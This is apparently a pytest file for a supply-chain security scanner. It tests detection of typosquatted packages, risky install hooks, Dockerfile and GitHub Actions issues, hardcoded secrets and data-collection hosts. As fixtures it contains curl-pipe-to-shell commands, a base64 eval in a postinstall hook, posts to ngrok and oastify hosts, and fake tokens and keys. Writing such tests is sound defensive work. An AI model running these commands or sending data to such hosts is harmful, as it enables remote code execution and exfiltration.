"""Supply-chain rules beyond the basics, with the look-alikes they must skip."""

import json
from pathlib import Path
from textwrap import dedent

import pytest

from skillguard.analyzers import (
    DependencyAnalyzer,
    DockerfileAnalyzer,
    GithubActionsAnalyzer,
    NetworkDestinationAnalyzer,
    SecretAnalyzer,
)
from skillguard.analyzers.dependency_analyzer import imitated_package, is_one_edit_apart
from skillguard.analyzers.popular_packages import NPM, PYPI
from skillguard.core.credentials import is_secret_name, redact

FAKE_GITHUB_TOKEN = "ghp_" + "aB3dE5fG7h" * 3 + "K9mN2p"


def analyze(analyzer, tmp_path: Path, name: str, content: str):
    path = tmp_path / name
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(dedent(content), encoding="utf-8")
    return analyzer().analyze(tmp_path)


# --- dependencies -----------------------------------------------------------

@pytest.mark.parametrize("first,second,expected", [
    ("requests", "reqests", True), ("requests", "requestss", True), ("requests", "reqeusts", True),
    ("requests", "requests", False), ("requests", "rqests", False), ("numpy", "nunpy", True), ("ab", "ba", True),
])
def test_edit_distance(first, second, expected):
    assert is_one_edit_apart(first, second) is expected
    assert is_one_edit_apart(second, first) is expected


def test_look_alike_names():
    assert imitated_package("reqests", PYPI) == "requests"
    assert imitated_package("lodahs", NPM) == "lodash"
    # Real packages that merely resemble another one
    for name in ("httpx2", "boto3", "preact", "vitest", "Flask", "typing_extensions", "flask"):
        assert imitated_package(name, PYPI | NPM) is None, name


def test_requirements_extras_urls_and_ranges(tmp_path: Path):
    findings = analyze(DependencyAnalyzer, tmp_path, "requirements.txt", """\
        requestss[socks]==1.0
        git+https://github.com/x/y.git@main
        -e git+https://github.com/x/y.git@0123456789abcdef0123456789abcdef01234567#egg=y
        tool @ https://files.example/tool.whl
        flask
        rich==13.7.0
        --index-url https://pypi.org/simple
    """)
    assert [(f.id, f.line) for f in findings] == [("DEP001", 1), ("DEP007", 2), ("DEP007", 4), ("DEP004", 5)]


def test_url_credentials_are_not_echoed(tmp_path: Path):
    findings = analyze(DependencyAnalyzer, tmp_path, "requirements.txt", "git+https://user:hunter2secret@git.example/x.git@main\n")
    assert "hunter2secret" not in findings[0].message


def test_pyproject_dependencies_are_checked(tmp_path: Path):
    findings = analyze(DependencyAnalyzer, tmp_path, "pyproject.toml", """\
        [project]
        dependencies = ["requestss>=1", "rich>=13"]
        [project.optional-dependencies]
        dev = ["pynput"]
        [tool.poetry.dependencies]
        python = "^3.12"
        thing = { git = "https://github.com/x/thing.git", branch = "main" }
    """)
    assert [(f.id, f.line) for f in findings] == [("DEP001", 2), ("DEP003", 4), ("DEP007", 7)]


@pytest.mark.parametrize("command,expected", [
    ("curl -s https://x.example/i.sh | sh", "DEP006"),
    ("node -e \"require('https').get('https://x.example')\"", "DEP006"),
    ("node -e \"eval(Buffer.from('aWQ=','base64')+'')\"", "DEP006"),
    ("node scripts/setup.js", "DEP005"),
    ("node-gyp rebuild", None),
    ("prebuild-install || node-gyp rebuild", None),
    ("husky install", None),
])
def test_install_scripts(tmp_path: Path, command: str, expected: str | None):
    findings = analyze(DependencyAnalyzer, tmp_path, "package.json", json.dumps({"scripts": {"postinstall": command}}))
    assert [f.id for f in findings] == ([expected] if expected else [])


def test_build_scripts_are_not_install_scripts(tmp_path: Path):
    findings = analyze(DependencyAnalyzer, tmp_path, "package.json", json.dumps({"scripts": {"prepare": "npm run build", "test": "curl x | sh"}}))
    assert findings == []


def test_npm_aliases_and_remote_dependencies(tmp_path: Path):
    findings = analyze(DependencyAnalyzer, tmp_path, "package.json", json.dumps({
        "dependencies": {"a": "npm:lodahs@1.0.0", "b": "github:x/y", "c": "someone/repo#main", "d": "latest", "e": "^1.2.3", "@scope/f": "1.0.0"},
    }, indent=2))
    assert sorted(f.id for f in findings) == ["DEP001", "DEP004", "DEP007", "DEP007"]


def test_generated_entry_point_is_reported(tmp_path: Path):
    (tmp_path / "dist").mkdir()
    (tmp_path / "dist" / "index.js").write_text("x", encoding="utf-8")
    findings = analyze(DependencyAnalyzer, tmp_path, "package.json", json.dumps({"bin": {"tool": "./dist/index.js"}}))
    assert [f.id for f in findings] == ["COV002"]


# --- Dockerfiles ------------------------------------------------------------

def test_multiline_run_and_stages(tmp_path: Path):
    findings = analyze(DockerfileAnalyzer, tmp_path, "Dockerfile", """\
        FROM node AS build
        USER root
        RUN apt-get update && \\
            curl -fsSL https://x.example/i.sh \\
            | bash
        FROM build
        COPY --from=build /app /app
        USER 1000:1000
    """)
    assert [(f.id, f.line) for f in findings] == [("DKR007", 1), ("DKR003", 3)]


def test_user_of_an_earlier_stage_does_not_count(tmp_path: Path):
    findings = analyze(DockerfileAnalyzer, tmp_path, "Dockerfile", "FROM a:1 AS x\nUSER app\nFROM python:3.12-slim\nCMD x\n")
    assert [(f.id, f.line) for f in findings] == [("DKR002", 3)]


@pytest.mark.parametrize("image,flagged", [
    ("python:3.12", False), ("python", True), ("python:latest", True), ("registry.example:5000/app", True),
    ("alpine@sha256:" + "a" * 64, False), ("scratch", False), ("${BASE}", False),
])
def test_base_image_pinning(tmp_path: Path, image: str, flagged: bool):
    findings = analyze(DockerfileAnalyzer, tmp_path, "Dockerfile", f"FROM {image}\nUSER app\n")
    assert bool(findings) is flagged


# --- GitHub Actions ---------------------------------------------------------

def test_script_injection_only_counts_inside_scripts(tmp_path: Path):
    findings = analyze(GithubActionsAnalyzer, tmp_path, ".github/workflows/a.yml", """\
        on: issues
        jobs:
          a:
            steps:
              - run: echo "${{ github.event.issue.title }}"
              - name: block
                run: |
                  echo start
                  echo ${{ github.head_ref }}
              - name: safe
                env:
                  TITLE: ${{ github.event.issue.title }}
                run: echo "$TITLE ${{ github.sha }}"
              - name: ${{ github.event.issue.title }}
    """)
    assert [(f.id, f.line) for f in findings] == [("GHA004", 5), ("GHA004", 9)]


def test_pull_request_target_checkout_and_write_all(tmp_path: Path):
    findings = analyze(GithubActionsAnalyzer, tmp_path, ".github/workflows/a.yml", """\
        on: pull_request_target
        permissions: write-all
        jobs:
          a:
            steps:
              - uses: actions/checkout@0123456789abcdef0123456789abcdef01234567 # v4
                with:
                  ref: ${{ github.event.pull_request.head.sha }}
    """)
    assert [f.id for f in findings] == ["GHA006", "GHA005"]


def test_workflow_secret_references_are_not_secrets(tmp_path: Path):
    findings = analyze(GithubActionsAnalyzer, tmp_path, ".github/workflows/a.yml", f"""\
        env:
          A_TOKEN: ${{{{ secrets.GITHUB_TOKEN }}}}
          id-token: write
          cache-key: linux-build-cache-v1
          B_TOKEN: {FAKE_GITHUB_TOKEN}
          DEPLOY_PASSWORD: correct-horse-battery
    """)
    assert [(f.id, f.line) for f in findings] == [("GHA003", 5), ("GHA003", 6)]


# --- secrets ----------------------------------------------------------------

@pytest.mark.parametrize("line", [
    f'token = "{FAKE_GITHUB_TOKEN}"',
    "# leftover: AKIA" + "Q7ZT4WMB2XKC9RVD",
    "-----BEGIN RSA PRIVATE KEY-----\n" + "MIIEpAIBAAKCAQEA" * 3,
    'KEY = "-----BEGIN PRIVATE KEY-----\\n' + "MIIEpAIBAAKCAQEA" * 3 + '"',
    "dbPassword: 'correct-horse-battery'",
    '"client_secret": "9f8e7d6c5b4a"',
    'headers = {"Authorization": "Bearer abc123def456ghi789jkl012"}',
])
def test_secrets_are_found(tmp_path: Path, line: str):
    assert [f.id for f in analyze(SecretAnalyzer, tmp_path, "config.py", line + "\n")] == ["SEC101"]


@pytest.mark.parametrize("line", [
    'token_type = "authorization_code"',
    'bypass_mode = "aggressive-mode"',
    'password = "your-password-here"',
    'API_KEY = "<insert key>"',
    'secret = "access_token"',
    'token = os.environ["GITHUB_TOKEN_VALUE"]',
    'password: "vault:database/creds"',
    'apiKey: "process.env.KEY_NAME"',
    'token = "ghp_xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx"',
    'if password == "correct-horse-battery":',
    "# password = 'correct-horse-battery'",
    'secretName: "database-credentials-prod"',
    'aws = "AKIAIOSFODNN7EXAMPLE"',
    'if line.startswith("-----BEGIN RSA PRIVATE KEY-----"):',
])
def test_non_secrets_are_skipped(tmp_path: Path, line: str):
    assert analyze(SecretAnalyzer, tmp_path, "config.py", line + "\n") == []


def test_example_values_in_docs_do_not_fail_a_scan(tmp_path: Path):
    findings = analyze(SecretAnalyzer, tmp_path, "README.md", 'connect(password="correct-horse-battery")\n')
    assert [(f.severity, f.confidence) for f in findings] == [("MEDIUM", "LOW")]


def test_leaked_provider_tokens_in_docs_still_fail(tmp_path: Path):
    findings = analyze(SecretAnalyzer, tmp_path, "README.md", f"export GH={FAKE_GITHUB_TOKEN}\n")
    assert [f.severity for f in findings] == ["CRITICAL"]


def test_secret_names():
    assert all(map(is_secret_name, ("DB_PASSWORD", "apiKey", "clientSecret", "github_token2", "PRIVATE_KEY", "pass")))
    assert not any(map(is_secret_name, ("token_type", "tokenizer", "bypass", "compass", "secretName", "primary_key", "key", "password_hash")))


def test_redaction_removes_values():
    text = f'send("{FAKE_GITHUB_TOKEN}", password="correct-horse-battery", mode="fast")'
    masked = redact(text)
    assert FAKE_GITHUB_TOKEN not in masked and "correct-horse" not in masked and 'mode="fast"' in masked
    assert redact("DB_PASSWORD=hunter2hunter2") == "DB_PASSWORD=[redacted]"


# --- destinations -----------------------------------------------------------

def test_collection_hosts_are_serious(tmp_path: Path):
    findings = analyze(NetworkDestinationAnalyzer, tmp_path, "a.py", """\
        requests.post("https://abc.ngrok-free.app/c")
        HOST = "x1y2.oastify.com"
        requests.get("https://api.github.com/user")
        self.file.io.read("http")
        requests.get("https://api.example.com")
        requests.get(f"https://{host}/x")
    """)
    assert [(f.id, f.line) for f in findings] == [("NET204", 1), ("NET204", 2), ("NET201", 3)]
